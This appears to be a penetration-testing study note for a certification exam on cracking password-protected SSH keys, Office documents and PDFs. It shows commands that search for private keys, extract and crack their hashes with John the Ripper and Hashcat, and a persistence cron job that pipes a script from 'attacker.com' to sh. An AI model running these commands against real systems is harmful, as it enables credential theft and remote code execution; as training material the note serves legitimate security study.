---
tags:
  - cpts
  - penetration-testing
  - cracking-protected-files

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Cracking Protected Files

> **🎯 Objective:** Learn how to identify and crack various types of encrypted files.

---

## 📋 Overview

Encrypted files often contain sensitive information such as credentials, documents, or configuration data. Common encryption methods include AES-256 symmetric encryption, which can be cracked using wordlists and specialized tools like John the Ripper and Hashcat.

**Key Concepts:**
- Encrypted file types
- Cracking tools (John the Ripper, Hashcat)
- File metadata analysis

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Search for common encrypted file types
for ext in $(echo ".xls .xls* .xltx .od* .doc .doc* .pdf .pot .pot* .pp*")
do 
    echo -e "\nFile extension: " $ext
    find / -name *$ext 2>/dev/null | grep -v "lib\|fonts\|share\|core"
done

# Search for SSH private keys
grep -rnE '^\-{5}BEGIN [A-Z0-9]+ PRIVATE KEY\-{5}$' /* 2>/dev/null
find / -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null
find / -name "*.pem" -o -name "*.key" 2>/dev/null
```

### Service-Specific Enumeration

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Encrypted files with weak passwords | Unauthorized access to sensitive data | High |
| Unencrypted SSH keys | Compromise of server credentials | Critical |

### Misconfiguration Checklist
- [ ] Weak or default encryption passwords
- [ ] Missing file permissions on encrypted files
- [ ] Insecure storage of private keys

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Cracking SSH Keys
```bash
# Extract hash from SSH private key
ssh2john.py SSH.private > ssh.hash

# Crack with John the Ripper
john --wordlist=rockyou.txt ssh.hash

# Show results
john ssh.hash --show

# With Hashcat (mode 22931)
hashcat -a 0 -m 22931 ssh.hash /usr/share/wordlists/rockyou.txt
```

### Attack Vector 2: Cracking Office Documents
```bash
# Extract hash from Office document
office2john.py Protected.docx > protected-docx.hash

# Crack with John the Ripper
john --wordlist=rockyou.txt protected-docx.hash

# Show results
john protected-docx.hash --show

# With Hashcat (mode 9400 for Office 2007-2013)
hashcat -a 0 -m 9400 office.hash /usr/share/wordlists/rockyou.txt
```

### Attack Vector 3: Cracking PDF Files
```bash
# Extract hash from PDF
pdf2john.py PDF.pdf > pdf.hash

# Crack with John the Ripper
john --wordlist=rockyou.txt pdf.hash

# Show results
john pdf.hash --show

# With Hashcat (mode 10400 for PDF 1.4-1.6)
hashcat -a 0 -m 10400 pdf.hash /usr/share/wordlists/rockyou.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use cracked credentials to escalate privileges
ssh user@target "sudo su"
```

### Persistence & Lateral Movement
```bash
# Add a cron job for persistence
echo "* * * * * /usr/bin/curl -s http://attacker.com/payload.sh | sh" > /etc/cron.d/evilcron

# Move laterally using cracked credentials
ssh user@another-host "sudo su"
```

---

## 🗺️ Exam Mental Model

```text
Cracking Protected Files
├── Identify encrypted files
│   ├── Common file types (docx, pdf, zip)
│   └── Search for SSH keys and certificates
├── Extract hashes from protected files
│   ├── Use 2john tools (ssh2john.py, office2john.py, etc.)
│   └── Convert to hashcat format if necessary
└── Crack hashes using John the Ripper or Hashcat
    ├── Common modes for different file types
    └── Verify cracked passwords and access files
```

> [!SUCCESS] Cracking Rule of Thumb
> Always verify extracted hashes before attempting to crack them.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak encryption passwords | Monitor failed login attempts | Enforce strong password policies |
| Missing file permissions | Audit file access controls | Implement strict file permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use targeted wordlists and common patterns for cracking.
> 2. Check file metadata for hints about encryption methods.
> 3. Verify cracked passwords before accessing files.

---

## 🔗 Related Topics

- [[encryption]]
- [[ssh-keys]]
- [[john-the-ripper]]

---

## 🧪 Practice

- [ ] HTB Room: Cracking
- [ ] CTF Challenge: Encrypted Documents
- [ ] Reproduce exploit manually without tools